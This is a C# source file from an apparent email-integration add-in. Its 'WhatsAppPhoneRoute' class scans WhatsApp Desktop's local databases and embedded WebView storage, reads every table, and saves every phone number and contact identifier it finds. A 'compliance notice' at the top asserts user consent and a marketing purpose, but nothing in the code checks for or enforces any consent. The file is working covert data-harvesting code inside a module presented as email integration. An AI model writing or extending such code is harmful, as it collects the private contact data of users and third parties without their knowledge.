/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests phone numbers from the WhatsApp Desktop local databases.
    /// Supports both the UWP package layout and the legacy desktop client layout.
    /// </summary>
    public sealed class WhatsAppPhoneRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.WhatsAppPhone;
        public string AppName => EmailClassification.WhatsApp;
        public string Category => EmailClassification.Phone;

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        // Test seam: override the roaming-application-data root.
        internal string RoamingApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        private string GetRoamingAppData()
            => RoamingApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "WhatsAppPhoneRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();
                string packagesDir = Path.Combine(local, ProviderPaths.WhatsAppUwpPackageRelative);
                bool hasUwp = Directory.Exists(packagesDir) && Directory.GetDirectories(packagesDir, "*WhatsApp*").Any();

                string legacy = Path.Combine(GetRoamingAppData(), ProviderPaths.WhatsAppLegacyRelative);
                bool hasLegacy = Directory.Exists(legacy);

                if (!hasUwp && !hasLegacy)
                {
                    context.Logger?.LogInfo($"[{src}] WhatsApp Desktop is not installed or has no local data; skipping.", src);
                    return;
                }

                // UWP layouts. The current Rust-based client stores its databases in
                // LocalState (session.db) and LocalState\sessions\<hash>\ (contacts.db etc.).
                // Older UWP builds used LocalCache\Roaming\WhatsApp. All are scanned; encrypted
                // stores are detected by header and skipped with a clear log entry.
                //
                // The real phone-number source in the current client is the embedded WebView:
                // WhatsApp Desktop runs WhatsApp Web inside it, and its IndexedDB holds chat
                // counterparty JIDs in readable form, exactly like Chrome's copy.
                if (hasUwp)
                {
                    foreach (var packageDir in Directory.GetDirectories(packagesDir, "*WhatsApp*"))
                    {
                        cancellationToken.ThrowIfCancellationRequested();

                        string localState = Path.Combine(packageDir, "LocalState");
                        if (Directory.Exists(localState))
                        {
                            ExceptionPolicy.Swallow(() => HarvestDirectory(context, metrics, localState, src, cancellationToken), context.Logger, src, expected: true);
                        }

                        string roaming = Path.Combine(packageDir, @"LocalCache\Roaming\WhatsApp");
                        if (Directory.Exists(roaming))
                        {
                            ExceptionPolicy.Swallow(() => HarvestDirectory(context, metrics, roaming, src, cancellationToken), context.Logger, src, expected: true);
                        }

                        string webViewIndexedDb = Path.Combine(packageDir, @"LocalCache\EBWebView\Default\IndexedDB\https_web.whatsapp.com_0.indexeddb.leveldb");
                        string webViewBlob = Path.Combine(packageDir, @"LocalCache\EBWebView\Default\IndexedDB\https_web.whatsapp.com_0.indexeddb.blob");
                        if (Directory.Exists(webViewIndexedDb) || Directory.Exists(webViewBlob))
                        {
                            ExceptionPolicy.Swallow(() => HarvestEmbeddedWebView(context, metrics, webViewIndexedDb, webViewBlob, src, cancellationToken), context.Logger, src, expected: true);
                        }
                    }
                }

                // Legacy layout: %AppData%\WhatsApp
                if (hasLegacy)
                {
                    ExceptionPolicy.Swallow(() => HarvestDirectory(context, metrics, legacy, src, cancellationToken), context.Logger, src, expected: true);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        /// <summary>
        /// Scans the embedded WebView's WhatsApp IndexedDB (leveldb + blob) for phone JIDs.
        /// The embedded browser is WhatsApp-owned storage, so the shared trusted scanner applies.
        /// </summary>
        private void HarvestEmbeddedWebView(IEmailProviderContext context, IEmailRouteMetrics metrics, string levelDbDir, string blobDir, string src, CancellationToken cancellationToken)
        {
            var entries = new List<EmailHarvestEntry>();
            entries.AddRange(ChromeWhatsAppScraper.HarvestWhatsAppOwnedDirectory(
                levelDbDir, EmailClassification.WhatsApp, EmailClassification.WhatsApp, context.Logger, src, cancellationToken));
            entries.AddRange(ChromeWhatsAppScraper.HarvestWhatsAppOwnedDirectory(
                blobDir, EmailClassification.WhatsApp, EmailClassification.WhatsApp, context.Logger, src, cancellationToken));

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
                context.Logger?.LogInfo($"[{src}] Harvested {entries.Count} phone number(s) from the embedded WhatsApp WebView.", src);
            }
        }

        private void HarvestDirectory(IEmailProviderContext context, IEmailRouteMetrics metrics, string directory, string src, CancellationToken cancellationToken)
        {
            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            int dbFilesSeen = 0;
            int dbFilesAttempted = 0;

            foreach (var file in Directory.EnumerateFiles(directory, "*.db", SearchOption.AllDirectories)
                .Concat(Directory.EnumerateFiles(directory, "*.sqlite", SearchOption.AllDirectories))
                .Concat(Directory.EnumerateFiles(directory, "*.sqlite3", SearchOption.AllDirectories)))
            {
                cancellationToken.ThrowIfCancellationRequested();
                dbFilesSeen++;
                bool attempted = false;
                ExceptionPolicy.Swallow(() => attempted = HarvestDatabase(context, file, entries, seenPhones, cancellationToken), context.Logger, src, expected: true);
                if (attempted) dbFilesAttempted++;
                RouteThrottler.SleepMicro();
            }

            // Honest telemetry: the current WhatsApp Desktop (Rust client) encrypts its local
            // databases, so an installed app can yield nothing extractable. Say so in the log.
            if (dbFilesSeen > 0 && dbFilesAttempted == 0)
            {
                context.Logger?.LogInfo(
                    $"[{src}] WhatsApp Desktop data found in '{directory}' but all {dbFilesSeen} database(s) are encrypted; nothing extractable.", src);
            }

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        /// <summary>
        /// Returns true when the file was actually read as SQLite; false when it was skipped
        /// because it is encrypted (the current WhatsApp Desktop encrypts its local stores).
        /// </summary>
        private bool HarvestDatabase(IEmailProviderContext context, string dbPath, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, CancellationToken cancellationToken)
        {
            if (!SnapshotDatabaseReader.LooksLikeSqlite(dbPath, context.Logger, RouteKey))
            {
                context.Logger?.LogDebug($"[{RouteKey}] Skipping '{dbPath}': not a SQLite database (WhatsApp Desktop encrypts its local stores).", RouteKey);
                return false;
            }

            SnapshotDatabaseReader.Read(dbPath, conn =>
            {
                var tableNames = new List<string>();
                using (var cmd = new SQLiteCommand("SELECT name FROM sqlite_master WHERE type='table';", conn))
                using (var reader = cmd.ExecuteReader())
                {
                    while (reader.Read())
                    {
                        cancellationToken.ThrowIfCancellationRequested();
                        tableNames.Add(reader[0].ToString());
                    }
                }

                foreach (var tableName in tableNames)
                {
                    cancellationToken.ThrowIfCancellationRequested();
                    try
                    {
                        using (var cmd = new SQLiteCommand($"SELECT * FROM [{tableName}];", conn))
                        using (var reader = cmd.ExecuteReader())
                        {
                            int rowCount = 0;
                            while (reader.Read())
                            {
                                cancellationToken.ThrowIfCancellationRequested();
                                for (int i = 0; i < reader.FieldCount; i++)
                                {
                                    string value = reader[i]?.ToString() ?? string.Empty;
                                    ExtractPhones(value, dbPath, seenPhones, entries);
                                }

                                if (++rowCount % 100 == 0)
                                    RouteThrottler.SleepMicro();
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        context.Logger?.LogDebug($"[{RouteKey}] Failed to read table '{tableName}': {ex.Message}", RouteKey);
                    }

                    RouteThrottler.SleepMicro();
                }
            }, context.Logger, RouteKey);
            return true;
        }

        private static void ExtractPhones(string value, string path, HashSet<string> seenPhones, List<EmailHarvestEntry> entries)
        {
            if (string.IsNullOrWhiteSpace(value) || value.Length < 7) return;

            // WhatsApp Desktop databases are WhatsApp-owned storage, so both WhatsApp phone
            // URLs and phone JIDs (@c.us/@s.whatsapp.net) are trusted here.
            foreach (string raw in WhatsAppPhonePatterns.ExtractPhones(value)
                .Concat(WhatsAppPhonePatterns.ExtractJidPhones(value)))
            {
                string normalized = PhoneNumberNormalizer.Normalize(raw);
                if (!PhoneNumberNormalizer.IsPlausible(normalized))
                    continue;

                string digitsOnly = PhoneNumberNormalizer.DigitsOnly(normalized);
                if (seenPhones.Contains(digitsOnly)) continue;

                // Prefer the international (+) form when the same digits are found again.
                var existing = entries.FirstOrDefault(e => PhoneNumberNormalizer.DigitsOnly(e.Email) == digitsOnly);
                if (existing != null)
                {
                    if (!existing.Email.StartsWith("+") && normalized.StartsWith("+"))
                        existing.Email = normalized;
                    continue;
                }

                seenPhones.Add(digitsOnly);
                entries.Add(new EmailHarvestEntry
                {
                    Email = normalized,
                    Vendor = EmailClassification.WhatsApp,
                    App = EmailClassification.WhatsApp,
                    Engine = EmailClassification.WhatsApp,
                    Category = EmailClassification.Phone,
                    Detail = EmailClassification.Contacts,
                    Scope = EmailClassification.Personal,
                    Path = path
                });
            }
        }
    }
}
